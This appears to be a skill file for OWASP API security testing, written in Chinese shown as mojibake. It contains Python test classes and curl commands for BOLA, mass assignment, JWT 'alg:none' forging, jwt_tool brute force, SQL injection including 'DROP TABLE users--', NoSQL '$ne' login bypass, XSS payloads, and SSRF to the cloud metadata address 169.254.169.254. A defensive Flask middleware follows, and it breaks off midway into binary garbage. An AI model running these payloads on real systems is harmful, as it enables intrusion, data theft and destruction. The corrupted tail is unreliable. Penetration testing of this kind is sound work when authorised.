---
name: csm-api-security-owasp-api
description: OWASP APIå®‰å…¨æµ‹è¯• â€” APIå®‰å…¨æ¨¡å— | API Security | éš¾åº¦â˜…â˜…â˜…â˜… | PTESæ¡†æ¶
---

# OWASP APIå®‰å…¨æµ‹è¯• (OWASP API Security Testing)

## æ¦‚è¿°

API æ˜¯ç°ä»£åº”ç”¨æ¶æ„çš„åŸºçŸ³ï¼Œä¹Ÿæ˜¯æœ€å¸¸è§çš„æ”»å‡»ç›®æ ‡ä¹‹ä¸€ã€‚OWASP API Security Top 10 åˆ—å‡ºäº† API æœ€å¸¸è§çš„ 10 ç±»å®‰å…¨é£é™©ã€‚æœ¬æŠ€èƒ½è¦†ç›– API å®‰å…¨æµ‹è¯•æ–¹æ³•è®ºã€è®¤è¯ç»•è¿‡ã€æ³¨å…¥æ”»å‡»ã€æ‰¹é‡åˆ†é…ï¼ˆMass Assignmentï¼‰å’Œé€Ÿç‡é™åˆ¶æµ‹è¯•ç­‰ã€‚

## æ ¸å¿ƒæŠ€èƒ½

### 1. OWASP API Security Top 10

```python
"""OWASP API Security Top 10 æ£€æµ‹"""

class APISecurityTest:
    """API å®‰å…¨æ£€æµ‹"""
    
    API_SECURITY_TOP_10 = {
        "API1:2023": "Broken Object Level Authorization (BOLA)",
        "API2:2023": "Broken Authentication",
        "API3:2023": "Broken Object Property Level Authorization",
        "API4:2023": "Unrestricted Resource Consumption",
        "API5:2023": "Broken Function Level Authorization",
        "API6:2023": "Unrestricted Access to Sensitive Business Flows",
        "API7:2023": "Server Side Request Forgery (SSRF)",
        "API8:2023": "Security Misconfiguration",
        "API9:2023": "Improper Inventory Management",
        "API10:2023": "Unsafe Consumption of APIs"
    }
    
    def __init__(self, base_url, api_key=None):
        self.base_url = base_url.rstrip("/")
        self.api_key = api_key
        self.findings = []
    
    def test_bola(self, session):
        """æµ‹è¯• BOLA â€” å¯¹è±¡çº§æˆæƒç¼ºé™·"""
        results = []
        
        # æµ‹è¯•1: ä¿®æ”¹ç”¨æˆ·IDè®¿é—®å…¶ä»–ç”¨æˆ·æ•°æ®
        endpoints = [
            ("GET", "/api/v1/users/1001"),
            ("GET", "/api/v1/users/1002"),
            ("GET", "/api/v1/users/1003"),
        ]
        
        for method, path in endpoints:
            response = session.request(method, f"{self.base_url}{path}")
            if response.status_code == 200:
                results.append({
                    "endpoint": path,
                    "issue": "BOLA â€” å¯è®¿é—®å…¶ä»–ç”¨æˆ·çš„æ•°æ®",
                    "severity": "CRITICAL"
                })
        
        return results
    
    def test_mass_assignment(self, session):
        """æµ‹è¯•æ‰¹é‡åˆ†é… (Mass Assignment)"""
        # å°è¯•æ·»åŠ é¢å¤–å­—æ®µ
        payload = {
            "username": "testuser",
            "password": "Test123!",
            "role": "admin",  # é¢å¤–å­—æ®µ
            "is_admin": True,  # é¢å¤–å­—æ®µ
            "balance": 999999  # é¢å¤–å­—æ®µ
        }
        
        response = session.post(
            f"{self.base_url}/api/v1/users",
            json=payload
        )
        
        if response.status_code == 200:
            data = response.json()
            if data.get("role") == "admin" or data.get("is_admin"):
                return {
                    "issue": "Mass Assignment â€” å¯é€šè¿‡è¯·æ±‚æ³¨å…¥ç®¡ç†å‘˜è§’è‰²",
                    "severity": "CRITICAL",
                    "details": "æœªå¯¹å¯å†™å­—æ®µåšç™½åå•é™åˆ¶"
                }
        return None
    
    def test_rate_limiting(self, session):
        """æµ‹è¯•é€Ÿç‡é™åˆ¶"""
        import time
        
        responses = []
        for i in range(100):
            response = session.get(f"{self.base_url}/api/v1/products")
            responses.append(response.status_code)
            if i % 10 == 9:
                time.sleep(0.1)
        
        # æ£€æŸ¥æ˜¯å¦æœ‰ 429 Too Many Requests
        has_rate_limit = any(code == 429 for code in responses)
        
        if not has_rate_limit:
            return {
                "issue": "Missing Rate Limiting",
                "severity": "MEDIUM",
                "details": "100æ¬¡è¯·æ±‚æœªè§¦å‘é€Ÿç‡é™åˆ¶",
                "status_codes": dict((code, responses.count(code)) for code in set(responses))
            }
        return None
    
    def generate_report(self):
        """ç”Ÿæˆæµ‹è¯•æŠ¥å‘Š"""
        return {
            "target": self.base_url,
            "total_findings": len(self.findings),
            "findings": self.findings,
            "coverage": list(self.API_SECURITY_TOP_10.keys())
        }

# ä½¿ç”¨ç¤ºä¾‹
tester = APISecurityTest("https://api.example.com")
print(f"API Security tests loaded for {tester.base_url}")
print(f"Coverage: {len(tester.API_SECURITY_TOP_10)} categories")
```

### 2. REST API æ¸—é€æµ‹è¯•

```bash
# REST API æ¸—é€æµ‹è¯•å‘½ä»¤é›†åˆ

# 1. ä¿¡æ¯æ”¶é›†
# å‘ç° API ç«¯ç‚¹
curl -s "https://api.example.com/" -H "Accept: application/json"
curl -s "https://api.example.com/swagger/v1/swagger.json"
curl -s "https://api.example.com/api/v1/"
curl -s "https://api.example.com/.well-known/openid-configuration"

# æšä¸¾ API ç‰ˆæœ¬
for version in v1 v2 v3 v4; do
    echo "=== $version ==="
    curl -s -o /dev/null -w "%{http_code}" "https://api.example.com/api/$version/users"
    echo ""
done

# 2. è®¤è¯ç»•è¿‡æµ‹è¯•
# Token ä¸ºç©º
curl -s "https://api.example.com/api/v1/admin/users" -H "Authorization: Bearer "

# Token æ ¼å¼é”™è¯¯
curl -s "https://api.example.com/api/v1/admin/users" -H "Authorization: Bearer invalid"

# åˆ é™¤è®¤è¯å¤´
curl -s "https://api.example.com/api/v1/admin/users"

# JWT æ”»å‡»
# ä¿®æ”¹ç®—æ³•ä¸º none
jwt_payload='{"alg":"none","typ":"JWT"}'
jwt_claims='{"sub":"admin","iat":1516239022,"exp":9999999999}'
# ä½¿ç”¨ç©ºç­¾å
echo "$(echo -n $jwt_payload | base64).$(echo -n $jwt_claims | base64)."

# å¼±å¯†é’¥çˆ†ç ´ (ä½¿ç”¨ jwt_tool)
python3 jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c -C -d wordlist.txt

# 3. å‚æ•°ç¯¡æ”¹
# æ‰¹é‡æšä¸¾ ID
for id in 1 2 3 4 5 10 100 1000; do
    curl -s "https://api.example.com/api/v1/users/$id" | jq '{id, username, email, role}'
done

# HTTP æ–¹æ³•ç¯¡æ”¹
curl -X PUT "https://api.example.com/api/v1/users/1" -H "Content-Type: application/json" -d '{"role":"admin"}'
curl -X DELETE "https://api.example.com/api/v1/users/1"
curl -X PATCH "https://api.example.com/api/v1/users/1" -H "Content-Type: application/json" -d '{"role":"admin"}'

# 4. SQL æ³¨å…¥æµ‹è¯•
curl -s "https://api.example.com/api/v1/users?name=admin' OR '1'='1"
curl -s "https://api.example.com/api/v1/users?id=1 UNION SELECT * FROM users"
curl -s "https://api.example.com/api/v1/users?order=id; DROP TABLE users--"

# 5. SSRF æµ‹è¯•
curl -s "https://api.example.com/api/v1/proxy?url=http://169.254.169.254/latest/meta-data/"
curl -s "https://api.example.com/api/v1/proxy?url=http://localhost:9200/"
curl -s "https://api.example.com/api/v1/proxy?url=http://127.0.0.1:8080/"
```

### 3. è‡ªåŠ¨åŒ– API æµ‹è¯•

```python
"""è‡ªåŠ¨åŒ– API å®‰å…¨æµ‹è¯•"""

import requests
import json

class APIAutomationTester:
    """API è‡ªåŠ¨åŒ–å®‰å…¨æµ‹è¯•"""
    
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.results = []
    
    def test_authentication(self):
        """æµ‹è¯•è®¤è¯æœºåˆ¶"""
        # æ— è®¤è¯è®¿é—®
        r = self.session.get(f"{self.base_url}/api/v1/admin/users")
        if r.status_code != 401 and r.status_code != 403:
            self.results.append({
                "test": "No Auth Access",
                "severity": "CRITICAL",
                "finding": "Admin endpoint accessible without authentication"
            })
        
        # å¼±å¯†ç æµ‹è¯•
        weak_passwords = ["admin", "password", "123456", "admin123"]
        for pw in weak_passwords:
            r = self.session.post(
                f"{self.base_url}/api/v1/auth/login",
                json={"username": "admin", "password": pw}
            )
            if r.status_code == 200:
                self.results.append({
                    "test": "Weak Password",
                    "severity": "HIGH",
                    "finding": f"Admin can login with password: {pw}"
                })
                break
    
    def test_authorization(self):
        """æµ‹è¯•æˆæƒç¼ºé™·"""
        # æ°´å¹³è¶Šæƒ: è®¿é—®å…¶ä»–ç”¨æˆ·çš„èµ„æº
        r = self.session.get(f"{self.base_url}/api/v1/orders/1001")
        if "user_id" in r.text:
            # å°è¯•è®¿é—®ä¸åŒç”¨æˆ·çš„è®¢å•
            r2 = self.session.get(f"{self.base_url}/api/v1/orders/1002")
            if r2.status_code == 200:
                self.results.append({
                    "test": "Horizontal Privilege Escalation",
                    "severity": "CRITICAL",
                    "finding": "Able to access other users' orders by changing ID"
                })
        
        # å‚ç›´è¶Šæƒ: è®¿é—®ç®¡ç†å‘˜åŠŸèƒ½
        r = self.session.get(f"{self.base_url}/api/v1/admin/health")
        if r.status_code == 200:
            self.results.append({
                "test": "Vertical Privilege Escalation",
                "severity": "HIGH",
                "finding": "Admin health endpoint accessible by regular user"
            })
    
    def test_input_validation(self):
        """æµ‹è¯•è¾“å…¥éªŒè¯"""
        # XSS
        payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(1)"
        ]
        for payload in payloads:
            r = self.session.get(
                f"{self.base_url}/api/v1/search?q={payload}"
            )
            if payload in r.text:
                self.results.append({
                    "test": "XSS",
                    "severity": "HIGH",
                    "finding": f"XSS payload reflected: {payload}"
                })
                break
        
        # NoSQL Injection (MongoDB)
        r = self.session.post(
            f"{self.base_url}/api/v1/auth/login",
            json={"username": {"$ne": None}, "password": {"$ne": None}}
        )
        if r.status_code == 200:
            self.results.append({
                "test": "NoSQL Injection",
                "severity": "CRITICAL",
                "finding": "NoSQL injection possible via $ne operator"
            })
    
    def run_full_scan(self):
        """æ‰§è¡Œå®Œæ•´æ‰«æ"""
        print(f"[*] Starting API security scan: {self.base_url}")
        self.test_authentication()
        self.test_authorization()
        self.test_input_validation()
        return {
            "target": self.base_url,
            "total": len(self.results),
            "findings": [r for r in self.results if r["severity"] in ["CRITICAL", "HIGH"]],
            "info": [r for r in self.results if r["severity"] not in ["CRITICAL", "HIGH"]]
        }

# ä½¿ç”¨ç¤ºä¾‹
tester = APIAutomationTester("https://api.example.com")
report = tester.run_full_scan()
print(json.dumps(report, indent=2))
```

### 4. API å®‰å…¨é˜²æŠ¤

```python
"""API å®‰å…¨é˜²æŠ¤ä¸­é—´ä»¶"""

from functools import wraps
from flask import request, jsonify, abort
import time

class APISecurityMiddleware:
    """API å®‰å…¨é˜²æŠ¤ä¸­é—´ä»¶"""
    
    def __init__(self, app=None):
        self.app = app
        self.rate_limit_store = {}
        self.allowed_origins = ["https://app.company.com"]
        self.api_key_store = {"key-abc123": "user1"}
    
    def rate_limit(self, max_requests=100, window_seconds=60):
        """é€Ÿç‡é™åˆ¶è£…é¥°å™¨"""
        def decorator(f):
            @wraps(f)
            def wrapper(*args, **kwargs):
                client_ip = request.remote_addr
                now = time.time()
                
                # åˆå§‹åŒ–æˆ–æ¸…ç†è¿‡æœŸè®°å½•
                if client_ip not in self.rate_limit_store:
                    self.rate_limit_store[client_ip] = []
                
                self.rate_limit_store[client_ip] = [
                    t for t in self.rate_limit_store[client_ip]
                    if now - t < window_seconds
                ]
                
                if len(self.rate_limit_store[client_ip]) >= max_requests:
                    return jsonify({
                        "error": "rate_limit_exceeded",
                        "message": "Too many requests"
                    }), 429
                
                self.rate_limit_store[client_ip].append(now)
                return f(*args, **kwargs)
            return wrapper
        return decorator
    
    def require_auth(self, f):
        """è®¤è¯‡
½CˆOUoÇŠñî­İ€Ñ$‘=qC«4"Mø{º1ü<ğlÈ‹ìUG¨CÔÙ«nÃÒ/×ÉÃ‚µ ¢R(ˆ¹yÕş§o#	v¡scƒ7m Ş÷ÕÀò¸ïÀTÚoÛ˜ÄÃ€b.R
€v=oÎü°,’EZJ”d…âzÅt†àn_óØ0£z4:×4x‰Bå!Bïp9}q?—,§ª)Ag–,I½opá$î/µ÷‡ŞqMšYòõ¤XòRšL0‹ì¶M˜mÂİmí¿Æøï.c6oE“K,£Cq:ü 0Î4ŸE[°‹<ŒJÂÖ"ãkÃvoØ{ñ¶DË
††#Ç%d‚·gWcäÃÄ42|Eö;=C¤Íİšçğõ×ê-Ï¾¯ofÿ F-§(±ãvşF&â3EÏ'¥ÌÙ±Üô—aÇ÷EûÆ1+
µÎŒY×€S*\‹éí¸ø‹©·Äá <¹T¦)5Lº'HÙ€{­ºúXöß‰¸·qÆ¸ñ4Å®™rù„V€·Ä©(Fûüuwc„ÒğéÚ/\ág[˜ê¿q6ç³1¡4æbo©\ÃIlûw%vü±Iv–è†uC“/_¡°'Ü4W'0ÚŠ¨ØÃˆLÙ´‚8uÔïÊø^	>ĞQÊ³Ëa"ÃM¸õüş˜*33ĞùÃ,üsRY€ÙH8y7v"ŒaKWñ_LRògrNÍÙÈ`½%•¦ô…oY€opÙ·ï<QÀXŞßO—ŠW+t‹XjíçsÜF"•¤ÂF€Ö"Ú¸ƒ©­õòÃjÓ:òÇ4®ØF§ÑQ/ck„?QngË´İ
<dÑŸm·Ğ<‰wc¬áš1ëÒZ®…8p¶ƒço<u†fT)a*ìA÷tj0Í•4_c»)Ìq×óò¢FW¯å•&XhÊJßú¸DXxDj6ªê Sš²›v}âÿ PZ2ı 3C¢úok{|­„‰©gSDä¿¥›6r¦ç°jkùïÏ1ŒµE^Ë:GG" uĞyoã¥!3Q´À0SIÍ”]øü¹ai­g5®› „¢-ïÿ †Öñ,AI—“¡%Ó0„˜¶¦M[…6î%yŒyšiÑ“V­zZ#¬]-e°¾ÀÛİÕ²;xõ.±Í€¸„çb7êûì5có°¦k8³û¾ H:…Áß°û¿kP@•˜…TSH³rÎòæÔü@ 	÷w‹;…AY"6pQÉÙEâ.ÿ ê·,1`šï(†rç„S-#søTßår;Î&’Ÿg°"H¦$LĞõI=s©­å¶§LûW¯e:tÊ†…Rlzİ·øƒÊØHÄöR‘!í5ÓaÙwãçå…#Ä€+<ú4Yy‰•lAµ­rx à˜2
$(ŒÓCØƒcÖ7ó"Üğ„mšÙ…zÑ Ã JªûøBkxìqÆ¥ª$BË F+,b(g 7P_¸fç†V<Jî(y•mâà]T‹bİÇ%ú]Q+ÒÆVEì;:ƒçbÀ`¢çºD¦*Æ9j‚ù‰õW®.À«P B5Ş_²ØIı˜KÙ¹·vÛ¯3‰¹—‚(º‘}")š2«õK¹ä	åŠˆFjúC2ÇFO¤0Üş-‰äAÀMCHcìîPœ¼·Išnº­ªÌÂÜÇWÆ}²¨]²øİ<¬k÷Àïr8€èh™¢Nº+æ‚#ß} 3\ü3E*Zº/§íIB{…ÖëàO Á˜Yúà™Bßp½oÙê'–4HÂÑÑ¤@$ú]ÿ Ã+ùã4îƒíñéŸeE¿ÇIÛÇlvÊ#gô¤7]2òB[·OÖÇÃ LDé(™›ÉÆ&.rYW{°ù®œ‡EVÚ^®V7eŠoòÃŠ=†ş˜ê]¢Í¯{ùjÃS¥ı}Xê™,£.cÀ]	øà2HÁ„#ĞAQÀ0ˆ¾×ÒüMñ0èı˜«I56h@=Ÿ–7HDfè4I¤Ú]öíCÜy[óÂª¾õI9«»zé€r\Ã…]—:Â¦M«}Íµà,½–%#Hª–·­Gó¾'üC‹­Ğ”l~ÇwÀYoIì­¡“G¬…ıÿ ¿–,z“ãóŸ´Ã«í§´W[`m»^KKUR½g*2òEıÚ;ybí“]ÕŒšH¼ÿ "ãôxië:|…dË‹ÜvİH?1ç‹wLÕÊ}bĞóG¦:;7c½ÆÛıqI=õK¦=Še%oî6Ï<N"G4<(PáB/9Ókí{şbØzf$g©jáVÓ–Ø•7ı]¼wğÃl’±"œ®†X3©ñ[vÜmošóÇôË»d5«¨ZÌİŠÚÜ|ørÇYXl¦‚T•†IVkŞ¨$÷Û­ŒÓêËV1=È®®Ñ×_•üğÀX©XÓˆñá²¦ZMÿ kk¼‚³>Å@d.Z.sø:¶>"ıÇ ºÊQå¿Uk~Çâ9âv\ªÑ9:‰G!ópÖñÇo¹bŠï0õ\_ rÕIĞwùùc4·L©@‚!7-#ÎØë8ª3ÊáÄ6ÚI7ï†Xå,j tlA„æß¸¦ş&ø31
ä•³*!ı4ûAq†%‹ûo•^%q”İ´ğSsÃåÏ M¬%§« V%Ú|¦®Ã×úøŒ7eÅk$íÓ¨L¢ëÆëcÛÊø åÔµ”)µæëdı±vãàF†9¬ØJ	$½nÕ¼?äòÀ°¤2Zã«zÌ@;Gqâ0´äIXylr ˆeB ÛÕüì9à>I õ•ye^æâÆÉÇ•õsÆ	å†ôU@æZ /›1QÀ©Ô»Dó… 45Íh‹Í”†z¾ã |ørÁS1‘èììClàxë—úòÅ6uº	zæ,#/`ÁÊ4m½–ıœ¶Á
~Š‰H¤f€?Ìß[GFvÆf=4…”Ø;Õàn{‰¿<—1lŠˆS5:IÃ7ôæ0ó(°Ûè°–2Cf†£õ Aå{ò8ß J®“[ÄZHî(måŒ9œH¢Jº_H‡e¦ı–=öÛ–€®µ®Dh,*7#}_óäqÄQ%ìTH‹54Á³‚¬MîûñïÒïÅ´³Ö5,ìdeÊ·$»·¤ó8œö>AÒ$¸xùÈe6¾“¬ÛÌxaé¸±MMVÄ´BËH¶ç¨Nş~X iEÊè`“,Ò‹i÷››ønx